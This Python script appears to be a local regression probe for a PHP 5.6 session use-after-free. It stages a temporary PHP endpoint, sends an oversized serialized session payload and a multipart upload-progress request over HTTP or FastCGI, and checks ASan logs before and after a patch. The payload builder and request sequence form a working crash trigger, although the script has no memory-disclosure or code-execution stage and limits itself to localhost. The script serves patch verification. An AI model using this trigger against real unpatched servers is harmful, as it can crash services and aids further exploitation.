#!/usr/bin/env python3
"""Local crash-only regression probe for PHP session UAF.

Requires an already-running ASan-instrumented web SAPI. No memory disclosure
or command-execution stage is included.
"""

import argparse
import datetime
import hashlib
import http.client
import json
import os
from pathlib import Path
import re
import secrets
import shutil
import socket
import struct
import subprocess
import sys
import tempfile
import time
from urllib.parse import urlencode


def parse_args():
    if sys.version_info < (3, 8):
        raise SystemExit("Python 3.8 이상이 필요합니다. Ubuntu 14.04 WSL에서는 python3.10을 사용하세요.")
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--port", type=int, required=True, help="local HTTP or FastCGI port")
    parser.add_argument("--transport", choices=("http", "fastcgi"), default="http")
    parser.add_argument("--webroot", type=Path, required=True, help="document root mapped to /; temporary PHP file is staged here")
    parser.add_argument("--url-prefix", default="/", help="URL prefix mapped to --webroot (HTTP mode)")
    parser.add_argument("--php-ini", type=Path, required=True, help="expected php_ini_loaded_file() path")
    parser.add_argument("--expect-version", default="5.6.40", help="expected PHP_VERSION; defaults to 5.6.40")
    parser.add_argument("--expect-sapi", choices=("apache2handler", "fpm-fcgi", "cgi-fcgi"),
                        help="optional effective PHP_SAPI check")
    parser.add_argument("--asan-binary", type=Path, required=True, help="running PHP binary or libphp5.so to verify ASan linkage")
    parser.add_argument("--asan-dir", type=Path, required=True, help="ASAN_OPTIONS log_path directory")
    parser.add_argument("--stage", choices=("before", "after"), required=True)
    parser.add_argument("--accept-producer-exit", action="store_true",
                        help="record an expected producer process exit without a new ASan report")
    parser.add_argument("--output-root", type=Path, default=Path("php5-post-rinit-results"))
    parser.add_argument("--payload-bytes", type=int, default=900000)
    parser.add_argument("--memory-limit", default="8M", help="producer-only memory_limit")
    parser.add_argument("--timeout", type=float, default=90.0)
    parser.add_argument("--asan-wait", type=float, default=4.0)
    args = parser.parse_args()
    if not 1 <= args.port <= 65535:
        parser.error("--port must be 1..65535")
    if not re.fullmatch(r"[1-9][0-9]*[KMG]", args.memory_limit):
        parser.error("--memory-limit must look like 8M")
    if args.payload_bytes < 100000 or args.payload_bytes > 5000000:
        parser.error("--payload-bytes must be 100000..5000000")
    if not args.url_prefix.startswith("/") or "?" in args.url_prefix:
        parser.error("--url-prefix must be an absolute URL path without a query")
    if args.accept_producer_exit and args.stage != "after":
        parser.error("--accept-producer-exit requires --stage after")
    return args


def asan_binary_facts(path):
    facts = {"path": str(path), "exists": path.is_file(), "instrumented": False, "libasan_linked": False}
    if not path.is_file():
        return facts
    for command, key, needle in (
        (["readelf", "-Ws", str(path)], "instrumented", "__asan_init"),
        (["ldd", str(path)], "libasan_linked", "libasan"),
    ):
        try:
            completed = subprocess.run(command, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                       universal_newlines=True, timeout=30, check=False)
            facts[key] = completed.returncode == 0 and needle in completed.stdout
        except (OSError, subprocess.TimeoutExpired):
            pass
    return facts


def request_http(port, method, path, body, headers, timeout):
    conn = http.client.HTTPConnection("127.0.0.1", port, timeout=timeout)
    try:
        conn.request(method, path, body=body, headers=headers)
        response = conn.getresponse()
        return {"status": response.status, "body": response.read().decode("utf-8", "replace")[:1000], "error": ""}
    except (OSError, http.client.HTTPException) as exc:
        return {"status": 0, "body": "", "error": type(exc).__name__ + ": " + str(exc)}
    finally:
        conn.close()


def fcgi_record(kind, content):
    padding = (-len(content)) % 8
    return struct.pack("!BBHHBB", 1, kind, 1, len(content), padding, 0) + content + b"\0" * padding


def fcgi_length(length):
    return bytes((length,)) if length < 128 else struct.pack("!I", length | 0x80000000)


def fcgi_pair(name, value):
    name, value = name.encode("latin1"), value.encode("latin1")
    return fcgi_length(len(name)) + fcgi_length(len(value)) + name + value


def recv_exact(sock, count):
    data = bytearray()
    while len(data) < count:
        part = sock.recv(count - len(data))
        if not part:
            raise EOFError("FastCGI peer closed")
        data.extend(part)
    return bytes(data)


def request_fastcgi(port, script, method, path, body, headers, timeout):
    route, _, query = path.partition("?")
    params = {
        "GATEWAY_INTERFACE": "CGI/1.1", "SERVER_SOFTWARE": "php5-local-probe",
        "SERVER_PROTOCOL": "HTTP/1.1", "REQUEST_METHOD": method,
        "SCRIPT_FILENAME": str(script), "SCRIPT_NAME": route,
        "REQUEST_URI": path, "QUERY_STRING": query,
        "DOCUMENT_ROOT": str(script.parent), "SERVER_NAME": "127.0.0.1",
        "SERVER_PORT": str(port), "REMOTE_ADDR": "127.0.0.1",
        "REDIRECT_STATUS": "1", "CONTENT_LENGTH": str(len(body)),
    }
    for name, value in headers.items():
        if name.lower() == "cookie":
            params["HTTP_COOKIE"] = value
        elif name.lower() == "content-type":
            params["CONTENT_TYPE"] = value
    encoded = b"".join(fcgi_pair(k, v) for k, v in params.items())
    wire = bytearray(fcgi_record(1, struct.pack("!HB5x", 1, 0)))
    for offset in range(0, len(encoded), 65535):
        wire.extend(fcgi_record(4, encoded[offset:offset + 65535]))
    wire.extend(fcgi_record(4, b""))
    for offset in range(0, len(body), 65535):
        wire.extend(fcgi_record(5, body[offset:offset + 65535]))
    wire.extend(fcgi_record(5, b""))
    stdout = bytearray()
    stderr = bytearray()
    try:
        with socket.create_connection(("127.0.0.1", port), timeout=timeout) as sock:
            sock.settimeout(timeout)
            sock.sendall(wire)
            while True:
                header = recv_exact(sock, 8)
                _, kind, _, length, padding, _ = struct.unpack("!BBHHBB", header)
                content = recv_exact(sock, length) if length else b""
                if padding:
                    recv_exact(sock, padding)
                if kind == 6:
                    stdout.extend(content)
                elif kind == 7:
                    stderr.extend(content)
                elif kind == 3:
                    break
    except (OSError, EOFError) as exc:
        stderr.extend((type(exc).__name__ + ": " + str(exc)).encode())
    head, separator, response_body = bytes(stdout).partition(b"\r\n\r\n")
    if not separator:
        head, separator, response_body = bytes(stdout).partition(b"\n\n")
    status = 200 if stdout else 0
    for line in head.replace(b"\r", b"").split(b"\n"):
        if line.lower().startswith(b"status:"):
            try:
                status = int(line.split(None, 2)[1])
            except (IndexError, ValueError):
                status = 0
    return {"status": status, "body": response_body.decode("utf-8", "replace")[:1000],
            "error": stderr.decode("utf-8", "replace")[:1000]}


def amplifier(target_bytes):
    child = b"a:1:{i:0;a:1:{i:0;N;}}"
    seed = b'a|s:32:"' + b"K" * 32 + b'";'
    count = max(16, (target_bytes - len(seed) - 32) // (len(child) + 14))
    items = (b"i:" + str(i).encode("ascii") + b";" + child for i in range(count))
    return seed + b"k|a:" + str(count).encode("ascii") + b":{" + b"".join(items) + b"}"


def multipart(progress_name):
    boundary = b"PHP5UAFPROBEBOUNDARY"
    body = bytearray()
    for name, filename, value in ((progress_name.encode("ascii"), None, b"observe"),
                                  (b"f", b"a.txt", b"x" * 32)):
        body.extend(b"--" + boundary + b'\r\nContent-Disposition: form-data; name="' + name + b'"')
        if filename:
            body.extend(b'; filename="' + filename + b'"\r\nContent-Type: text/plain')
        body.extend(b"\r\n\r\n" + value + b"\r\n")
    body.extend(b"--" + boundary + b"--\r\n")
    return boundary.decode("ascii"), bytes(body)


def process_identity(pid):
    try:
        raw = Path("/proc/{}/stat".format(pid)).read_text()
        fields = raw.rsplit(")", 1)[1].split()
        return fields[19] if fields[0] != "Z" else None
    except (OSError, IndexError):
        return None


def runtime_asan_facts(pid, binary):
    facts = {"maps_readable": False, "binary_mapped": False, "libasan_loaded": False}
    try:
        mappings = Path("/proc/{}/maps".format(pid)).read_text(errors="replace")
    except OSError:
        return facts
    facts["maps_readable"] = True
    facts["binary_mapped"] = str(binary) in mappings
    facts["libasan_loaded"] = "libasan.so" in mappings
    return facts


def asan_snapshot(directory):
    return {path.name: (path.stat().st_mtime_ns, path.stat().st_size)
            for path in directory.glob("asan.*") if path.is_file()}


def parse_health(response):
    if response["status"] != 200:
        return {}
    return dict(line.split("=", 1) for line in response["body"].splitlines() if "=" in line)


def php_literal(value):
    return value.replace("\\", "\\\\").replace("'", "\\'")


def run(args, result_dir):
    result = {"stage": args.stage.upper(), "transport": args.transport, "port": args.port,
              "expected_version": args.expect_version,
              "started_at": datetime.datetime.now().astimezone().isoformat(),
              "verdict": "INCONCLUSIVE", "reason": "", "requests": {}, "asan_files": []}
    root = args.webroot.resolve()
    ini = args.php_ini.resolve()
    binary = args.asan_binary.resolve()
    asan_dir = args.asan_dir.resolve()
    result["paths"] = {"webroot": str(root), "php_ini": str(ini),
                       "asan_binary": str(binary), "asan_dir": str(asan_dir)}
    result["asan_binary_facts"] = asan_binary_facts(binary)
    if not root.is_dir() or not ini.is_file() or not asan_dir.is_dir():
        result["reason"] = "webroot, php.ini 또는 ASan 로그 디렉터리가 없음"
        return result
    if not result["asan_binary_facts"]["instrumented"]:
        result["reason"] = "대상 PHP 바이너리의 ASan 계측을 확인할 수 없음"
        return result
    prefix_parts = args.url_prefix.strip("/").split("/") if args.url_prefix.strip("/") else []
    if any(not re.fullmatch(r"[A-Za-z0-9_.-]+", part) for part in prefix_parts):
        result["reason"] = "지원하지 않는 URL prefix"
        return result

    token = secrets.token_hex(16)
    sid = secrets.token_hex(16)
    name = "php5-uaf-{}.php".format(token)
    endpoint = root / name
    pid_dir = Path(tempfile.mkdtemp(prefix="php5-uaf-"))
    os.chmod(str(pid_dir), 0o777)
    pid_file = pid_dir / "producer.pid"
    path = args.url_prefix.rstrip("/") + "/" + name
    template = (Path(__file__).resolve().parent / "post-rinit-uaf-probe.php.in").read_text()
    source = (template.replace("__PROBE_TOKEN__", token)
              .replace("__PRODUCER_PID_FILE__", php_literal(str(pid_file)))
              .replace("__PRODUCER_MEMORY_LIMIT__", args.memory_limit))
    result["endpoint_path"] = str(endpoint)
    result["endpoint_sha256"] = hashlib.sha256(source.encode()).hexdigest()
    result["session_id"] = sid
    endpoint_created = False
    try:
        with endpoint.open("x") as handle:
            endpoint_created = True
            handle.write(source)
        endpoint.chmod(0o644)
        sender = (lambda method, route, body, headers:
                  request_http(args.port, method, route, body, headers, args.timeout)) if args.transport == "http" else (
                  lambda method, route, body, headers:
                  request_fastcgi(args.port, endpoint, method, route, body, headers, args.timeout))
        query = "?" + urlencode({"k": token})
        health_response = sender("GET", path + query + "&health=1", b"", {})
        health = parse_health(health_response)
        result["requests"]["health"] = health_response
        result["health"] = health
        try:
            health_pid = int(health.get("PID", ""))
        except ValueError:
            health_pid = None
        result["runtime_asan_facts"] = runtime_asan_facts(health_pid, binary) if health_pid else {}
        checks = {
            "php_version": health.get("PHP_VERSION") == args.expect_version,
            "php_ini": bool(health.get("PHP_INI")) and
                       os.path.realpath(health.get("PHP_INI", "")) == str(ini),
            "serializer": health.get("SESSION_SERIALIZER") == "php",
            "upload_progress": health.get("PROGRESS_ENABLED", "").lower() in ("1", "on", "true"),
            "only_cookies": health.get("ONLY_COOKIES", "").lower() in ("1", "on", "true"),
            "post_data_reading": health.get("POST_DATA_READING", "").lower() in ("1", "on", "true"),
            "sapi": not args.expect_sapi or health.get("PHP_SAPI") == args.expect_sapi,
            "asan_runtime": (result["runtime_asan_facts"].get("binary_mapped", False) and
                             result["runtime_asan_facts"].get("libasan_loaded", False)),
        }
        result["preflight_checks"] = checks
        if not all(checks.values()):
            result["reason"] = "PHP 버전, php.ini, 세션 설정 또는 실행 worker의 ASan 매핑 확인 실패"
            return result
        cookie = {"Cookie": "{}={}".format(health["SESSION_NAME"], sid)}
        result["requests"]["seed"] = sender("GET", path + query + "&seed=1", b"", cookie)
        if result["requests"]["seed"]["status"] != 200 or "SEED_OK" not in result["requests"]["seed"]["body"]:
            result["reason"] = "seed 요청 실패"
            return result
        baseline = asan_snapshot(asan_dir)
        payload = amplifier(args.payload_bytes)
        result["payload_bytes"] = len(payload)
        form = b"p=" + payload
        producer_headers = dict(cookie, **{"Content-Type": "application/x-www-form-urlencoded"})
        result["requests"]["producer"] = sender("POST", path + query, form, producer_headers)
        time.sleep(0.5)
        try:
            producer_pid = int(pid_file.read_text().strip())
        except (OSError, ValueError):
            producer_pid = None
        result["producer_pid"] = producer_pid
        identity = process_identity(producer_pid) if producer_pid else None
        result["producer_alive_before_consumer"] = identity is not None
        producer = result["requests"]["producer"]
        oom_body = bool(re.search(r"Allowed memory size of \d+ bytes exhausted", producer["body"]))
        result["producer_oom_observed"] = oom_body
        if args.accept_producer_exit and producer_pid and identity is None and producer["status"] in (0, 500):
            time.sleep(args.asan_wait)
            changed = [p for p in asan_dir.glob("asan.*") if p.is_file() and
                       (p.name not in baseline or (p.stat().st_mtime_ns, p.stat().st_size) != baseline[p.name])]
            log_dir = result_dir / "asan"
            log_dir.mkdir(exist_ok=True)
            for source_log in changed:
                destination = log_dir / source_log.name
                shutil.copy2(str(source_log), str(destination))
                result["asan_files"].append(str(destination))
            result["asan_uaf_files"] = [p for p in result["asan_files"]
                                        if "ERROR: AddressSanitizer: heap-use-after-free" in
                                        Path(p).read_text(errors="replace")]
            if not changed:
                result["verdict"] = "PRODUCER_EXITED_NO_ASAN"
                result["reason"] = "producer PID가 consumer 전에 종료됨, 신규 ASan 로그 없음"
            else:
                result["reason"] = "producer 종료 시 신규 ASan 로그 발생"
            return result
        if (not oom_body and producer["status"] != 500) or identity is None:
            result["reason"] = "producer OOM 또는 동일 프로세스 생존 확인 실패"
            return result
        boundary, body = multipart(health["PROGRESS_NAME"])
        consumer_headers = dict(cookie, **{"Content-Type": "multipart/form-data; boundary=" + boundary})
        result["requests"]["consumer"] = sender("POST", path + query, body, consumer_headers)
        result["producer_alive_after_consumer"] = process_identity(producer_pid) == identity
        deadline = time.monotonic() + args.asan_wait
        changed = []
        while True:
            changed = [p for p in asan_dir.glob("asan.*") if p.is_file() and
                       (p.name not in baseline or (p.stat().st_mtime_ns, p.stat().st_size) != baseline[p.name])]
            if changed or time.monotonic() >= deadline:
                break
            time.sleep(0.2)
        log_dir = result_dir / "asan"
        log_dir.mkdir(exist_ok=True)
        matched_uaf = []
        for source_log in changed:
            destination = log_dir / source_log.name
            shutil.copy2(str(source_log), str(destination))
            content = destination.read_text(errors="replace")
            result["asan_files"].append(str(destination))
            if "ERROR: AddressSanitizer: heap-use-after-free" in content:
                matched_uaf.append(str(destination))
        result["asan_uaf_files"] = matched_uaf
        matching_pid = [p for p in matched_uaf if p.endswith("." + str(producer_pid))]
        if matching_pid and not result["producer_alive_after_consumer"]:
            result["verdict"] = "CONTROL_REPRODUCED" if args.stage == "before" else "PATCH_STILL_VULNERABLE"
            result["reason"] = "producer PID의 ASan UAF 확인"
        elif not changed and result["requests"]["consumer"]["status"] == 200 and result["producer_alive_after_consumer"]:
            consumer_pid = re.search(r"GROW_OK PID=(\d+)", result["requests"]["consumer"]["body"])
            if consumer_pid and int(consumer_pid.group(1)) == producer_pid:
                result["verdict"] = "CONTROL_NOT_REPRODUCED" if args.stage == "before" else "NO_UAF_OBSERVED"
                result["reason"] = "같은 PID의 consumer 정상 완료, 신규 ASan 로그 없음"
            else:
                result["reason"] = "consumer가 다른 worker에서 처리됨"
        else:
            result["reason"] = "ASan 로그 또는 consumer 결과가 판정 조건을 충족하지 않음"
        return result
    finally:
        if endpoint_created:
            endpoint.unlink()
        if pid_file.exists():
            pid_file.unlink()
        pid_dir.rmdir()


def main():
    args = parse_args()
    stamp = datetime.datetime.now().strftime("%Y%m%d-%H%M%S")
    result_dir = args.output_root.resolve() / (stamp + "-" + secrets.token_hex(4))
    result_dir.mkdir(parents=True, exist_ok=False)
    try:
        result = run(args, result_dir)
    except Exception as exc:
        result = {"verdict": "INCONCLUSIVE", "reason": type(exc).__name__ + ": " + str(exc),
                  "stage": args.stage.upper(), "transport": args.transport, "port": args.port}
    result["result_dir"] = str(result_dir)
    (result_dir / "summary.json").write_text(json.dumps(result, indent=2, ensure_ascii=False) + "\n")
    print(json.dumps({"verdict": result["verdict"], "reason": result["reason"],
                      "result_dir": str(result_dir), "asan_uaf_files": result.get("asan_uaf_files", [])},
                     indent=2, ensure_ascii=False))
    return 0 if result["verdict"] in ("CONTROL_REPRODUCED", "NO_UAF_OBSERVED",
                                      "PRODUCER_EXITED_NO_ASAN") else 1


if __name__ == "__main__":
    sys.exit(main())
